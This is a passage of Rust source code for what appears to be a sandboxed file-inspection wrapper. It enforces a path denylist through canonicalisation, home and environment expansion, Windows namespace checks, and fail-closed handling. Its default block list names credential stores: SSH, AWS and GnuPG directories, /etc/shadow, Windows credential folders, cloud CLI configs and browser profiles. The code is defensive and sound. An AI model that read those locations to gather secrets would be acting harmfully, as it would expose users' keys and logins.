            )))
        });
        Some(result)
    }

    async fn list_opened_directory(
        &self,
        canonical: &Path,
        file: std::fs::File,
    ) -> Option<Result<JudgeToolResponse, WrapperAccessError>> {
        if self.has_in_memory_fixtures() {
            return None;
        }
        let canonical = canonical.to_path_buf();
        let prefixes = self.config.blocked_prefixes.clone();
        #[cfg(all(test, unix))]
        let opened_gate = self.opened_path_gate.clone();
        let result = tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            #[cfg(all(test, unix))]
            if let Some(gate) = opened_gate {
                gate.wait();
            }
            let names = opened_path::directory_names(file, &canonical, MAX_DIRECTORY_ENTRIES)
                .map_err(|error| WrapperAccessError::io("directory read failed", error))?;
            Ok(JudgeToolResponse::text(names.join("\n")))
        })
        .await
        .unwrap_or_else(|error| {
            Err(WrapperAccessError::Transport(format!(
                "directory inspection failed: {error}"
            )))
        });
        Some(result)
    }

    async fn list_directory(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError> {
        enforce_not_blocked_candidate_async(
            &self.request_policy_path(path),
            &self.config.blocked_prefixes,
        )
        .await?;
        let candidate = self.policy_candidate_path(Path::new(path))?;
        enforce_not_blocked_candidate_async(&candidate, &self.config.blocked_prefixes).await?;
        #[cfg(windows)]
        enforce_windows_relative_ancestor_policy_async(
            path,
            &candidate,
            &self.config.blocked_prefixes,
        )
        .await?;
        if let Some(entries) = self.memory_directory(path) {
            return Ok(JudgeToolResponse::text(
                entries
                    .into_iter()
                    .take(MAX_DIRECTORY_ENTRIES)
                    .collect::<Vec<_>>()
                    .join("\n"),
            ));
        }

        self.inspect_filesystem(self.filesystem_candidate_path(Path::new(path)), true)
            .await
    }

    async fn get_workspace_listing(&self) -> Result<JudgeToolResponse, WrapperAccessError> {
        if let Some(root) = &self.config.workspace_root {
            let policy_root = self.absolute_policy_path(root.clone())?;
            enforce_not_blocked_candidate_async(&policy_root, &self.config.blocked_prefixes)
                .await?;
            if let Some(root_string) = root.to_str()
                && let Some(entries) = self.memory_directory(root_string)
            {
                enforce_not_blocked_async(root_string, &self.config.blocked_prefixes).await?;
                return Ok(JudgeToolResponse::text(
                    entries
                        .into_iter()
                        .take(MAX_DIRECTORY_ENTRIES)
                        .collect::<Vec<_>>()
                        .join("\n"),
                ));
            }
            return self.inspect_filesystem(root.clone(), true).await;
        }

        let keys = self
            .files
            .keys()
            .take(MAX_DIRECTORY_ENTRIES)
            .cloned()
            .collect::<Vec<_>>();
        for key in &keys {
            enforce_not_blocked_async(key, &self.config.blocked_prefixes).await?;
            let candidate = self.policy_candidate_path(Path::new(key))?;
            enforce_not_blocked_candidate_async(&candidate, &self.config.blocked_prefixes).await?;
        }
        Ok(JudgeToolResponse::text(keys.join("\n")))
    }

    async fn get_git_status(&self) -> Result<JudgeToolResponse, WrapperAccessError> {
        if let Some(status) = &self.git_status {
            return Ok(JudgeToolResponse::text(status.clone()));
        }

        let Some(root) = &self.config.workspace_root else {
            return Err(WrapperAccessError::Transport(
                "loopback git status not configured".into(),
            ));
        };
        git_status::inspect(root.clone(), self.config.blocked_prefixes.clone()).await
    }

    async fn get_env_vars(&self) -> Result<EnvVarsResponse, WrapperAccessError> {
        Ok(EnvVarsResponse::projected(
            self.env_vars
                .iter()
                .map(|(key, value)| (key.clone(), value.clone())),
        ))
    }
}

/// Default file-inspection denylist for secrets and sensitive virtual filesystems.
pub fn default_blocked_prefixes() -> Vec<String> {
    #[cfg(windows)]
    let mut prefixes = [
        r"%USERPROFILE%\.ssh",
        r"%USERPROFILE%\.aws",
        r"%USERPROFILE%\.gnupg",
    ]
    .into_iter()
    .map(str::to_string)
    .collect::<Vec<_>>();

    #[cfg(not(windows))]
    let mut prefixes = ["~/.ssh", "~/.aws", "~/.gnupg"]
        .into_iter()
        .map(str::to_string)
        .collect::<Vec<_>>();

    #[cfg(not(windows))]
    prefixes.extend(["/etc/shadow", "/proc/"].into_iter().map(str::to_string));

    // Keep these as environment-relative templates so status/config output
    // never has to disclose the wrapper user's profile path.  The Windows
    // matcher expands them only for the local preflight and fails closed if
    // an expansion cannot be resolved.
    #[cfg(windows)]
    prefixes.extend(
        [
            r"%USERPROFILE%\.config\gcloud",
            r"%APPDATA%\Microsoft\Credentials",
            r"%APPDATA%\Microsoft\Protect",
            r"%LOCALAPPDATA%\Microsoft\Credentials",
            r"%LOCALAPPDATA%\Microsoft\Protect",
            r"%APPDATA%\GitHub CLI",
            r"%APPDATA%\gcloud",
            r"%APPDATA%\Mozilla\Firefox\Profiles",
            r"%LOCALAPPDATA%\Google\Chrome\User Data",
            r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
        ]
        .into_iter()
        .map(str::to_string),
    );

    prefixes
}

pub fn blocked_prefix_match(path: &str, blocked_prefixes: &[String]) -> Option<String> {
    blocked_prefix_match_path(Path::new(path), blocked_prefixes)
}

/// Filesystem-backed policy preflight without blocking the async executor.
pub async fn blocked_prefix_match_async(
    path: &str,
    blocked_prefixes: &[String],
) -> Result<Option<String>, WrapperAccessError> {
    let path = PathBuf::from(path);
    let prefixes = blocked_prefixes.to_vec();
    tokio::task::spawn_blocking(move || blocked_prefix_match_path(&path, &prefixes))
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("path policy check failed: {error}"))
        })
}

#[cfg(not(windows))]
fn blocked_prefix_match_path(path: &Path, blocked_prefixes: &[String]) -> Option<String> {
    let mut candidates = native_path_candidates(path);
    if let Ok(canonical) = std::fs::canonicalize(path) {
        candidates.insert(0, canonical);
    }
    blocked_prefix_match_candidates(&candidates, blocked_prefixes)
}

#[cfg(not(windows))]
fn blocked_prefix_match_candidates(
    candidates: &[PathBuf],
    blocked_prefixes: &[String],
) -> Option<String> {
    let home = resolve_unix_home();
    blocked_prefix_match_candidates_with(candidates, blocked_prefixes, home.as_deref())
}

#[cfg(not(windows))]
fn blocked_prefix_match_candidates_with(
    candidates: &[PathBuf],
    blocked_prefixes: &[String],
    home: Option<&Path>,
) -> Option<String> {
    blocked_prefixes.iter().find_map(|prefix| {
        let prefix_path = Path::new(prefix);
        if (prefix_path == Path::new("~") || prefix_path.strip_prefix("~").is_ok())
            && home.is_none()
        {
            // Fail closed when a `~/` blocked prefix cannot be expanded.
            return Some(prefix.clone());
        }
        let mut prefixes = native_path_candidates_with(prefix_path, home);
        // A configured alias must protect the same target when addressed by
        // its real name. Retain lexical candidates for missing prefixes too.
        let canonical_prefixes = prefixes
            .iter()
            .filter_map(|prefix| std::fs::canonicalize(prefix).ok())
            .collect::<Vec<_>>();
        prefixes.extend(canonical_prefixes);
        candidates
            .iter()
            .any(|candidate| {
                let local_fold = mw_core::mount_casefold::deny_fold_for_local_path(candidate);
                prefixes.iter().any(|prefix| {
                    !prefix.as_os_str().is_empty()
                        && (mw_core::credential_paths::deny_starts_with(candidate, prefix)
                            || mw_core::credential_paths::deny_starts_with_with(
                                candidate, prefix, local_fold,
                            ))
                })
            })
            .then(|| prefix.clone())
    })
}

#[cfg(windows)]
fn blocked_prefix_match_path(path: &Path, blocked_prefixes: &[String]) -> Option<String> {
    // An empty list is an explicit allow-all test/configuration choice.  For
    // every configured policy, an unrepresentable path is denied rather than
    // being converted through lossy Unicode or an ambiguous Windows alias.
    if blocked_prefixes.is_empty() {
        return None;
    }

    let candidates = match windows_path_candidates(path) {
        Ok(candidates) => candidates,
        Err(_) => return blocked_prefixes.first().cloned(),
    };
    blocked_prefix_match_candidates(&candidates, blocked_prefixes)
}

#[cfg(windows)]
fn blocked_prefix_match_candidates(
    candidates: &[WindowsLexicalPath],
    blocked_prefixes: &[String],
) -> Option<String> {
    if candidates.iter().any(windows_path_has_unresolved_root) {
        // A drive-relative path depends on the process's per-drive current
        // directory, while a root-relative path depends on the current drive.
        // Neither can be safely reduced to an absolute policy root here.
        return blocked_prefixes.first().cloned();
    }

    blocked_prefixes.iter().find_map(|prefix| {
        let prefixes = match windows_prefix_candidates(prefix) {
            Ok(prefixes) if !prefixes.is_empty() => prefixes,
            // A configured environment-relative prefix that cannot be
            // resolved must not silently turn the policy into an allow.
            Err(_) | Ok(_) => return Some(prefix.clone()),
        };
        if prefixes.iter().any(windows_path_has_unresolved_root) {
            // A drive-relative or root-relative configured prefix cannot be
            // compared reliably with an absolute request. Treat it as an
            // invalid policy entry instead of silently ignoring it.
            return Some(prefix.clone());
        }
        prefixes
            .iter()
            .any(|blocked| {
                candidates
                    .iter()
                    .any(|candidate| windows_path_is_prefix(blocked, candidate))
            })
            .then(|| prefix.clone())
    })
}

pub(crate) async fn enforce_not_blocked_async(
    path: &str,
    blocked_prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    if let Some(prefix) = blocked_prefix_match_async(path, blocked_prefixes).await? {
        Err(WrapperAccessError::BlockedPrefix {
            path: path.to_string(),
            prefix,
        })
    } else {
        Ok(())
    }
}

async fn enforce_not_blocked_candidate_async(
    path: &Path,
    blocked_prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    let path = path.to_path_buf();
    let prefixes = blocked_prefixes.to_vec();
    tokio::task::spawn_blocking(move || enforce_not_blocked_path(&path, &prefixes))
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("path policy check failed: {error}"))
        })?
}

/// Native lexical and nearest-existing-ancestor observations, not an access
/// grant. Re-observe at admission; ordinary inspection must still run.
#[cfg(windows)]
#[derive(Debug)]
pub struct WindowsRelativePathObservations {
    lexical: PathBuf,
    resolved: PathBuf,
    lexical_key: WindowsLexicalPath,
    resolved_key: WindowsLexicalPath,
    root_lexical: PathBuf,
    root_resolved: PathBuf,
}

#[cfg(windows)]
impl WindowsRelativePathObservations {
    pub fn paths(&self) -> [&Path; 2] {
        [&self.lexical, &self.resolved]
    }

    /// Positive containment needs exact, lossless component evidence. The
    /// expanding Unicode deny fold must never establish this allow decision.
    /// Canonical spellings that differ are conservatively refused; this is
    /// not a filesystem-identity or race-free-containment guarantee.
    pub fn stays_in_workspace(&self) -> bool {
        let exact_prefix = |root: &Path, candidate: &Path| {
            let mut parts = candidate.components();
            root.components().all(|part| {
                parts
                    .next()
                    .is_some_and(|next| next.as_os_str() == part.as_os_str())
            })
        };
        exact_prefix(&self.root_lexical, &self.lexical)
            && exact_prefix(&self.root_resolved, &self.resolved)
    }

    /// Compare both observations with both meanings of a private directory,
    /// using the wrapper's native namespace/case/component policy.
    pub fn intersects_directory(&self, directory: &Path) -> Result<bool, WrapperAccessError> {
        let prefixes = windows_ancestor_path_candidates(directory)
            .ok_or_else(windows_relative_observation_refusal)?;
        Ok(prefixes.iter().any(|prefix| {
            [&self.lexical_key, &self.resolved_key]
                .into_iter()
                .any(|candidate| windows_path_is_prefix(prefix, candidate))
        }))
    }
}

#[cfg(windows)]
fn windows_relative_observation_refusal() -> WrapperAccessError {
    WrapperAccessError::Transport("cannot establish strict Windows workspace-relative path".into())
}

/// Observe a strict original request under exactly the selected local root.
/// This performs bounded metadata resolution and never reads file contents.
#[cfg(windows)]
pub fn windows_relative_path_observations(
    request: &str,
    workspace: &Path,
) -> Result<WindowsRelativePathObservations, WrapperAccessError> {
    let refuse = windows_relative_observation_refusal;
    let root = workspace.to_str().ok_or_else(refuse)?;
    if request.trim() != request
        || request.starts_with("~/")
        || !workspace.is_absolute()
        || !windows_can_bind_workspace_relative(request, root)
    {
        return Err(refuse());
    }
    let absolute_key = |path: &Path| {
        let key =
            normalize_windows_path(path.to_str().ok_or_else(refuse)?).map_err(|_| refuse())?;
        if windows_path_has_unresolved_root(&key) {
            return Err(refuse());
        }
        Ok(key)
    };
    let canonical_root = std::fs::canonicalize(workspace).map_err(|_| refuse())?;
    if !std::fs::metadata(&canonical_root)
        .map_err(|_| refuse())?
        .is_dir()
    {
        return Err(refuse());
    }
    // Retain strict root validation, but keep its lossless canonical path
    // rather than its conservative deny key for the containment decision.
    absolute_key(&canonical_root)?;
    let lexical = workspace.join(request);
    let resolved = windows_policy_path_from_existing_ancestor(&lexical).map_err(|_| refuse())?;
    Ok(WindowsRelativePathObservations {
        lexical_key: absolute_key(&lexical)?,
        resolved_key: absolute_key(&resolved)?,
        root_lexical: workspace.to_path_buf(),
        root_resolved: canonical_root,
        lexical,
        resolved,
    })
}

// Only the newly admitted Windows workspace-relative calls take this stricter
// preflight. The raw-request and workspace-bound checks above still run first;
// remote requests, absolute Loopback requests and Unix policy are unchanged.
#[cfg(windows)]
async fn enforce_windows_relative_ancestor_policy_async(
    request: &str,
    candidate: &Path,
    prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    if prefixes.is_empty()
        || !matches!(
            normalize_windows_path(request),
            Ok(WindowsLexicalPath {
                root: WindowsPathRoot::Relative,
                ..
            })
        )
    {
        return Ok(());
    }
    let candidate = candidate.to_path_buf();
    let prefixes = prefixes.to_vec();
    tokio::task::spawn_blocking(move || {
        let denied = |prefix: &String| WrapperAccessError::BlockedPrefix {
            path: candidate.to_string_lossy().into_owned(),
            prefix: prefix.clone(),
        };
        let candidates =
            windows_ancestor_path_candidates(&candidate).ok_or_else(|| denied(&prefixes[0]))?;
        for prefix in &prefixes {
            for expanded in expand_windows_prefix(prefix).map_err(|_| denied(prefix))? {
                let blocked = windows_ancestor_path_candidates(Path::new(&expanded))
                    .ok_or_else(|| denied(prefix))?;
                if blocked.iter().any(|blocked| {
                    candidates
                        .iter()
                        .any(|candidate| windows_path_is_prefix(blocked, candidate))
                }) {
                    return Err(denied(prefix));
                }
            }
        }
        Ok(())
    })
    .await
    .map_err(|error| WrapperAccessError::Transport(format!("path policy check failed: {error}")))?
}

#[cfg(windows)]
fn windows_ancestor_path_candidates(path: &Path) -> Option<[WindowsLexicalPath; 2]> {
    let lexical = normalize_windows_path(path.to_str()?).ok()?;
    if windows_path_has_unresolved_root(&lexical) {
        return None;
    }
    let resolved = windows_policy_path_from_existing_ancestor(path).ok()?;
    let resolved = normalize_windows_path(resolved.to_str()?).ok()?;
    if windows_path_has_unresolved_root(&resolved) {
        return None;
    }
    // Keep both spellings: a lexical deny must survive canonical aliasing, and
    // an uncreated leaf must not hide a blocked target behind an existing alias.
    Some([lexical, resolved])
}

#[cfg(any(windows, test))]
const MAX_WINDOWS_POLICY_ANCESTORS: usize = 256;

#[cfg(windows)]
fn windows_policy_path_from_existing_ancestor(path: &Path) -> std::io::Result<PathBuf> {
    windows_policy_path_from_existing_ancestor_with(
        path,
        |ancestor| std::fs::symlink_metadata(ancestor).map(|_| ()),
        |ancestor| {
            let canonical = std::fs::canonicalize(ancestor)?;
            let directory = std::fs::metadata(&canonical)?.is_dir();
            Ok((canonical, directory))
        },
    )
}

// The probes are injected only to exercise error handling and the walk bound
// without depending on process privileges. Production uses no-follow metadata
// and canonicalization above; it never treats a failed resolution as absence.
#[cfg(any(windows, test))]
fn windows_policy_path_from_existing_ancestor_with(
    path: &Path,
    mut probe: impl FnMut(&Path) -> std::io::Result<()>,
    mut resolve: impl FnMut(&Path) -> std::io::Result<(PathBuf, bool)>,
) -> std::io::Result<PathBuf> {
    let invalid = || {
        std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "cannot establish a bounded existing policy ancestor",
        )
    };
    let mut ancestor = path;
    let mut suffix = Vec::new();
    for _ in 0..MAX_WINDOWS_POLICY_ANCESTORS {
        match probe(ancestor) {
            Ok(()) => {
                // An existing dangling junction is not a missing directory.
                // Any resolution/permission error here is terminal.
                let (mut canonical, directory) = resolve(ancestor)?;
                if !suffix.is_empty() && !directory {
                    return Err(invalid());
                }
                for component in suffix.into_iter().rev() {
                    canonical.push(component);
                }
                return Ok(canonical);
            }
            // Win32 ERROR_FILE_NOT_FOUND and ERROR_PATH_NOT_FOUND only. Do
            // not climb past access-denied, sharing, invalid-name or reparse
            // resolution failures, even if another error kind looks similar.
            Err(error) if matches!(error.raw_os_error(), Some(2 | 3)) => {}
            Err(error) => return Err(error),
        }
        let component = match ancestor.components().next_back() {
            Some(std::path::Component::Normal(component)) => component.to_os_string(),
            _ => return Err(invalid()),
        };
        ancestor = ancestor.parent().ok_or_else(invalid)?;
        suffix.push(component);
    }
    Err(invalid())
}

fn enforce_not_blocked_path(path: &Path, prefixes: &[String]) -> Result<(), WrapperAccessError> {
    if let Some(prefix) = blocked_prefix_match_path(path, prefixes) {
        return Err(WrapperAccessError::BlockedPrefix {
            // Lossy display is allowed for an error, never for authorization or I/O.
            path: path.to_string_lossy().into_owned(),
            prefix,
        });
    }
    Ok(())
}

#[cfg(any(unix, windows))]
fn enforce_not_blocked_canonical_path(
    path: &Path,
    prefixes: &[String],
) -> Result<(), WrapperAccessError> {
    #[cfg(unix)]
    let candidates = [path.to_path_buf()];
    #[cfg(windows)]
    let candidates = [normalize_windows_path(path.to_str().ok_or_else(|| {
        WrapperAccessError::Transport("canonical path is not representable".into())
    })?)
    .map_err(|_| WrapperAccessError::Transport("canonical path is ambiguous".into()))?];
    if let Some(prefix) = blocked_prefix_match_candidates(&candidates, prefixes) {
        return Err(WrapperAccessError::BlockedPrefix {
            path: path.to_string_lossy().into_owned(),
            prefix,
        });
    }
    Ok(())
}

#[cfg(not(windows))]
fn resolve_unix_home() -> Option<PathBuf> {
    if let Some(home) = std::env::var_os("HOME")
        && !home.is_empty()
    {
        return Some(PathBuf::from(home));
    }
    #[cfg(unix)]
    {
        use std::ffi::CStr;
        use std::os::unix::ffi::OsStrExt;
        // SAFETY: queries the current effective user's passwd entry via thread-safe `getpwuid_r`.
        unsafe {
            let uid = libc::geteuid();
            let suggested = libc::sysconf(libc::_SC_GETPW_R_SIZE_MAX);
            let mut buf_len = if suggested > 0 {
                (suggested as usize).min(64 * 1024)
            } else {
                4096
            };
            loop {
                let mut pwd = std::mem::zeroed::<libc::passwd>();
                let mut buf = vec![0u8; buf_len];
                let mut result = std::ptr::null_mut::<libc::passwd>();
                let rc = libc::getpwuid_r(
                    uid,
                    &mut pwd,
                    buf.as_mut_ptr().cast::<libc::c_char>(),
                    buf.len(),
                    &mut result,
                );
                if rc == libc::ERANGE && buf_len < 64 * 1024 {
                    buf_len = (buf_len * 2).min(64 * 1024);
                    continue;
                }
                if rc != 0 || result.is_null() || pwd.pw_dir.is_null() {
                    return None;
                }
                let bytes = CStr::from_ptr(pwd.pw_dir).to_bytes();
                if bytes.is_empty() {
                    return None;
                }
                return Some(PathBuf::from(std::ffi::OsStr::from_bytes(bytes)));
            }
        }
    }
    #[cfg(not(unix))]
    None
}

#[cfg(not(windows))]
fn native_path_candidates(path: &Path) -> Vec<PathBuf> {
    let home = resolve_unix_home();
    native_path_candidates_with(path, home.as_deref())
}

#[cfg(not(windows))]
fn native_path_candidates_with(path: &Path, home: Option<&Path>) -> Vec<PathBuf> {
    let mut candidates = vec![normalize_native_path(path)];
    if let Ok(rest) = path.strip_prefix("~")
        && let Some(home) = home
    {
        candidates.push(normalize_native_path(&home.join(rest)));
    }
    candidates
}

#[cfg(not(windows))]
fn normalize_native_path(path: &Path) -> PathBuf {
    use std::path::Component;
    let mut normalized = PathBuf::new();
    for component in path.components() {
        match component {
            Component::CurDir => {}
            Component::ParentDir => {
                if matches!(
                    normalized.components().next_back(),
                    Some(Component::Normal(_))
                ) {
                    normalized.pop();
                } else if !normalized.has_root() {
                    normalized.push(component);
                }
            }
            _ => normalized.push(component),
        }
    }
    normalized
}

#[cfg(any(windows, test))]
#[derive(Debug, Clone, PartialEq, Eq)]
enum WindowsPathRoot {
    Relative,
    RootRelative,
    DriveAbsolute(char),
    DriveRelative(char),
    Unc { server: String, share: String },
}

#[cfg(any(windows, test))]
#[derive(Debug, Clone, PartialEq, Eq)]
struct WindowsLexicalPath {
    root: WindowsPathRoot,
    components: Vec<String>,
}

#[cfg(any(windows, test))]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum WindowsPathError {
    Empty,
    UnsupportedNamespace,
    UnsafeComponent,
    UnresolvedParent,
}

/// Normalize a Windows path without consulting the host OS.
///
/// This deliberately models only names for which the wrapper can make a
/// deterministic policy decision. Device namespaces, relative/root-relative/
/// drive-relative paths that depend on an unknown current directory, ADS
/// syntax, and reserved device names are rejected so a nonempty policy can
/// deny them.
#[cfg(any(windows, test))]
fn normalize_windows_path(raw: &str) -> Result<WindowsLexicalPath, WindowsPathError> {
    let normalized = raw.replace('/', "\\");
    if normalized.is_empty() {
        return Err(WindowsPathError::Empty);
    }
    if normalized.chars().any(|character| character == '\0') {
        return Err(WindowsPathError::UnsafeComponent);
    }

    if let Some(rest) = strip_windows_prefix(&normalized, r"\\?\") {
        if let Some(unc) = strip_windows_prefix(rest, "UNC\\") {
            return parse_windows_unc(unc);
        }
        // Extended paths are safe to compare only when they explicitly carry
        // a rooted drive.  GLOBALROOT, Volume GUID, and other namespaces are
        // not aliases that this lexical policy can safely resolve.
        if !has_windows_drive_prefix(rest) || !rest[2..].starts_with('\\') {
            return Err(WindowsPathError::UnsupportedNamespace);
        }
        return parse_windows_drive(rest);
    }
    if strip_windows_prefix(&normalized, r"\\.\").is_some() {
        return Err(WindowsPathError::UnsupportedNamespace);
    }
    if let Some(rest) = normalized.strip_prefix(r"\\") {
        return parse_windows_unc(rest);
    }
    if has_windows_drive_prefix(&normalized) {
        return parse_windows_drive(&normalized);
    }

    let (root, tail, rooted) = if let Some(rest) = normalized.strip_prefix('\\') {
        (WindowsPathRoot::RootRelative, rest, true)
    } else {
        (WindowsPathRoot::Relative, normalized.as_str(), false)
    };
    Ok(WindowsLexicalPath {
        root,
        components: normalize_windows_components(tail, rooted)?,
    })
}

#[cfg(any(windows, test))]
fn strip_windows_prefix<'a>(value: &'a str, prefix: &str) -> Option<&'a str> {
    value
        .get(..prefix.len())
        .filter(|head| head.eq_ignore_ascii_case(prefix))
        .map(|_| &value[prefix.len()..])
}

#[cfg(any(windows, test))]
fn has_windows_drive_prefix(value: &str) -> bool {
    value
        .as_bytes()
        .first()
        .is_some_and(|byte| byte.is_ascii_alphabetic())
        && value.as_bytes().get(1) == Some(&b':')
}

#[cfg(any(windows, test))]
fn parse_windows_drive(value: &str) -> Result<WindowsLexicalPath, WindowsPathError> {
    let drive = value
        .as_bytes()
        .first()
        .copied()
        .map(|byte| byte.to_ascii_lowercase() as char)
        .ok_or(WindowsPathError::Empty)?;
    let tail = value.get(2..).ok_or(WindowsPathError::Empty)?;
    let rooted = tail.starts_with('\\');
    let tail = tail.trim_start_matches('\\');
    Ok(WindowsLexicalPath {
        root: if rooted {
            WindowsPathRoot::DriveAbsolute(drive)
        } else {
            WindowsPathRoot::DriveRelative(drive)
        },
        components: normalize_windows_components(tail, rooted)?,
    })
}

#[cfg(any(windows, test))]
fn parse_windows_unc(value: &str) -> Result<WindowsLexicalPath, WindowsPathError> {
    let mut parts = value.split('\\').filter(|part| !part.is_empty());
    let server = parts.next().ok_or(WindowsPathError::UnsupportedNamespace)?;
    let share = parts.next().ok_or(WindowsPathError::UnsupportedNamespace)?;
    let tail = parts.collect::<Vec<_>>().join("\\");
    Ok(WindowsLexicalPath {
        root: WindowsPathRoot::Unc {
            server: fold_windows_component(server)?,
            share: fold_windows_component(share)?,
        },
        components: normalize_windows_components(&tail, true)?,
    })
}

#[cfg(any(windows, test))]
fn normalize_windows_components(tail: &str, rooted: bool) -> Result<Vec<String>, WindowsPathError> {
    let mut components = Vec::new();
    for component in tail.split('\\') {
        match component {
            "" | "." => continue,
            ".." => {
                if components.pop().is_none() && !rooted {
                    return Err(WindowsPathError::UnresolvedParent);
                }
            }
            component => components.push(fold_windows_component(component)?),
        }
    }
    Ok(components)
}

#[cfg(any(windows, test))]
fn fold_windows_component(component: &str) -> Result<String, WindowsPathError> {
    if component.is_empty()
        || component.ends_with('.')
        || component.ends_with(' ')
        || component.chars().any(|character| {
            character.is_control() || matches!(character, '<' | '>' | '"' | '|' | '?' | '*' | ':')
        })
    {
        return Err(WindowsPathError::UnsafeComponent);
    }

    let stem = component.split('.').next().unwrap_or_default();
    let reserved = stem.to_ascii_uppercase();
    if matches!(
        reserved.as_str(),
        "CON"
            | "PRN"
            | "AUX"
            | "NUL"
            | "COM1"
            | "COM2"
            | "COM3"
            | "COM4"
            | "COM5"
            | "COM6"
            | "COM7"
            | "COM8"
            | "COM9"
            | "LPT1"
            | "LPT2"
            | "LPT3"
            | "LPT4"
            | "LPT5"
            | "LPT6"
            | "LPT7"
            | "LPT8"
            | "LPT9"
            | "COM¹"
            | "COM²"
            | "COM³"
            | "LPT¹"
            | "LPT²"
            | "LPT³"
    ) {
        return Err(WindowsPathError::UnsafeComponent);
    }

    // Uppercase folding is a portable approximation of Windows' ordinal
    // case-insensitive path comparison. In particular, it groups characters
    // such as Greek sigma and final sigma that lowercase folding separates.
    Ok(component.chars().flat_map(char::to_uppercase).collect())
}

#[cfg(any(windows, test))]
fn windows_path_is_prefix(prefix: &WindowsLexicalPath, candidate: &WindowsLexicalPath) -> bool {
    prefix.root == candidate.root && candidate.components.starts_with(&prefix.components)
}

#[cfg(any(windows, test))]
fn windows_path_has_unresolved_root(path: &WindowsLexicalPath) -> bool {
    matches!(
        &path.root,
        WindowsPathRoot::Relative
            | WindowsPathRoot::RootRelative
            | WindowsPathRoot::DriveRelative(_)
    )
}

// Only LoopbackWrapper has authority to bind a request to its local workspace.
// Keep parent traversal on the unresolved-request deny path: joining a verbatim
// root may otherwise remove `..` before policy can inspect the original name.
#[cfg(any(windows, test))]
fn windows_can_bind_workspace_relative(request: &str, root: &str) -> bool {
    if request.split(['/', '\\']).any(|part| part == "..") {
        return false;
    }
    matches!(
        normalize_windows_path(request),
        Ok(WindowsLexicalPath {
            root: WindowsPathRoot::Relative,
            ..
        })
    ) && normalize_windows_path(root).is_ok_and(|root| !windows_path_has_unresolved_root(&root))
}

#[cfg(windows)]
fn windows_path_candidates(path: &Path) -> Result<Vec<WindowsLexicalPath>, WindowsPathError> {
    let raw = path.to_str().ok_or(WindowsPathError::UnsafeComponent)?;
    let mut candidates = vec![normalize_windows_path(raw)?];
    if let Ok(canonical) = std::fs::canonicalize(path) {
        let canonical = canonical
            .to_str()
            .ok_or(WindowsPathError::UnsafeComponent)?;
        let canonical = normalize_windows_path(canonical)?;
        if !candidates.contains(&canonical) {
            candidates.insert(0, canonical);
        }
    }
    Ok(candidates)
}

#[cfg(windows)]
fn windows_prefix_candidates(prefix: &str) -> Result<Vec<WindowsLexicalPath>, WindowsPathError> {
    let mut candidates = Vec::new();
    for expanded in expand_windows_prefix(prefix)? {
        candidates.push(normalize_windows_path(&expanded)?);
        if let Ok(canonical) = std::fs::canonicalize(Path::new(&expanded)) {
            let canonical = canonical
                .to_str()
                .ok_or(WindowsPathError::UnsafeComponent)?;
            let canonical = normalize_windows_path(canonical)?;
            if !candidates.contains(&canonical) {
                candidates.push(canonical);
            }
        }
    }
    Ok(candidates)
}

#[cfg(windows)]
fn expand_windows_prefix(prefix: &str) -> Result<Vec<String>, WindowsPathError> {
    expand_windows_prefix_with_env(prefix, windows_env_value)
}

#[cfg(any(windows, test))]
fn expand_windows_prefix_with_env(
    prefix: &str,
    mut env_value: impl FnMut(&str) -> Option<String>,
) -> Result<Vec<String>, WindowsPathError> {
    let mut expanded = prefix.to_string();
    if expanded == "~" || expanded.starts_with("~/") || expanded.starts_with(r"~\") {
        let home = env_value("USERPROFILE").ok_or(WindowsPathError::UnsupportedNamespace)?;
        expanded.replace_range(..1, &home);
    }

    let mut output = String::with_capacity(expanded.len());
    let mut rest = expanded.as_str();
    while let Some(start) = rest.find('%') {
        output.push_str(&rest[..start]);
        let token = &rest[start + 1..];
        let end = token
            .find('%')
            .ok_or(WindowsPathError::UnsupportedNamespace)?;
        let name = &token[..end];
        if name.is_empty() {
            return Err(WindowsPathError::UnsupportedNamespace);
        }
        output.push_str(&env_value(name).ok_or(WindowsPathError::UnsupportedNamespace)?);
        rest = &token[end + 1..];
    }
    output.push_str(rest);
    Ok(vec![output])
}

#[cfg(windows)]
fn windows_env_value(name: &str) -> Option<String> {
    std::env::var_os(name).and_then(|value| value.into_string().ok())
}

fn normalize_prefix(path: &str) -> String {
    let mut parts = Vec::new();
    for segment in path.split('/') {
        match segment {
            "" | "." => continue,
            ".." => {
                let _ = parts.pop();
            }
            other => parts.push(other),
        }
    }

    if path.starts_with('/') {
        if parts.is_empty() {
            "/".into()
        } else {
            format!("/{}", parts.join("/"))
        }
    } else {
        parts.join("/")
    }
}

fn cap_file_content_with(content: &str, bounds: FileReadBounds) -> String {
    let by_lines = match bounds.max_lines {
        Some(limit) => content.lines().take(limit).collect::<Vec<_>>().join("\n"),
        None => content.lines().collect::<Vec<_>>().join("\n"),
    };
    if by_lines.len() <= bounds.max_bytes {
        return by_lines;
    }

    let mut end = bounds.max_bytes;
    while !by_lines.is_char_boundary(end) {
        end -= 1;
    }
    by_lines[..end].to_string()
}

fn cap_file_content(content: &str) -> String {
    cap_file_content_with(content, FileReadBounds::DEFAULT)
}

/// Whether [`cap_file_content_with`] drops text from `content` (more than
/// `bounds.max_lines` lines, or more than `bounds.max_bytes` once joined). The
/// final line break and CRLF normalisation don't count as a cut.
fn cap_cuts_with(content: &str, bounds: FileReadBounds) -> bool {
    let mut bytes = 0usize;
    for (index, line) in content.lines().enumerate() {
        if bounds.max_lines.is_some_and(|limit| index == limit) {
            return true;
        }
        bytes += line.len() + usize::from(index > 0);
        if bytes > bounds.max_bytes {
            return true;
        }
    }
    false
}

/// A memory fixture read: capped exactly like a file (U12, W-10).
fn capped_memory_file_with(content: &str, bounds: FileReadBounds) -> JudgeToolResponse {
    let truncated = cap_cuts_with(content, bounds);
    let mut response = JudgeToolResponse::file(
        cap_file_content_with(content, bounds),
        truncated,
        Some(content.len() as u64),
    );
    response.ends_with_newline = (!truncated).then(|| content.ends_with('\n'));
    response
}

/// `path` as an absolute spelling with no `.`/`..` and no redundant
